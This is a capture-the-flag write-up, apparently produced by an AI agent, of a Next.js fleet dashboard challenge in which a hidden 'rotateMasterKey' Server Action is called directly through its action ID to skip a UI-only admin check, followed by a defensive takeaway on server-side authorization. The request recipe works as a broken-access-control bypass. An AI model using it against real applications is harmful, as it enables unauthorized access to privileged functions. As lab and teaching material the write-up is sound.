# Need To Know

## Challenge Overview

A regional ops dashboard used by fleet management teams to monitor vehicle status. The page appeared minimal — just a few stat tiles — but the browser downloads significantly more code than what gets rendered.

The challenge hinted: *"Somewhere in what your browser already downloaded is a function this dashboard would rather you not call yourself."*

Target: `https://16.178.198.97:8445/`

## Initial Reconnaissance

The page loaded as a standard Next.js application with:
- A login form with pre-filled credentials (`ops_demo` / `FleetOps2026!`)
- Only framework JS chunks were initially downloaded (React, Next.js router)
- No app-specific code until after authentication

## Login & Dashboard Access

Using the browser tool, I authenticated with the pre-filled demo credentials. After login, the URL navigated to `/dashboard` and a new app-specific chunk was fetched:

```
app/dashboard/page-072a1462d7823250.js
```

This chunk contained the application logic — including three hidden server-side references created via Next.js `createServerReference`:

| Reference ID | Purpose |
|---|---|
| `607f7769e56d192f55e330682d03024a29b94c9d` | `rotateMasterKey()` → returns `{status, masterKey}` |
| `83b3e16a42b36bd72d5c05c2b29946080843c8f9` | maintenanceQueue |
| `7fb44debca576332c92361f2f1de62b7a91422f1` | fleet data |
| `0432e71d89b082111f62fdd3f6956abbadbbf9e3` | logout |

## The Hidden Function

The `rotateMasterKey` Server Action is the core vulnerability:

```javascript
async function s() {
  let e = await l();  // l = createServerReference("607f7769e56d192f55e330682d03024a29b94c9d")
  t(t => [..."rotateMasterKey -> ".concat(e.status,": ").concat(e.masterKey)])
}
```

Called via: `(0,n.jsx)("button",{onClick:s,className:"rounded-lg bg-primary px-3 py-2 text-xs font-semibold text-white hover:bg-primaryho",children:"Rotate Telematics Master Key"})`

**Crucially:** The "Admin Tools" section with this button is only rendered when `role === "admin"`. The demo user has role `operator` — so the button is hidden from the UI.

But the server reference is already downloaded to the browser. The server-side handler performs **no re-authorization** — it simply executes.

## The Bypass

I invoked `rotateMasterKey` directly as a Next.js Server Action, bypassing the entirely UI gate:

```
POST /dashboard
Headers:
  Accept: text/x-component
  Next-Action: 607f7769e56d192f55e330682d03024a29b94c9d
  Next-Router-State-Tree: <encoded tree>
Body: multipart form with `1_$ACTION_ID_607f7769e56d192f55e330682d03024a29b94c9d` field
```

Result:

```json
{"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}
```

## Flag

```
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Key Takeaway

Anything shipped to the browser — including Server Action references — can be invoked by the client. UI-only authorization (hiding a button based on `role` / checking `role === "admin"`) is **not** a server-side control. The server must re-validate permissions on every incoming action, never trust code that reaches it from the client.

## Related Patterns

This is a common anti-pattern in Next.js + React applications:

- Server actions / RSC references computed on the server and sent to the client
- Authorization gates that only check `role` in the React render tree
- No re-validation of permissions when the client calls the action directly
- The `createServerReference` / `createServerAction` pattern without server-side guards

The fix: always perform authorization checks inside the Server Action handler itself, using the authenticated session/user context, not relying on UI state or `role` props that can be bypassed by invoking the action endpoint directly.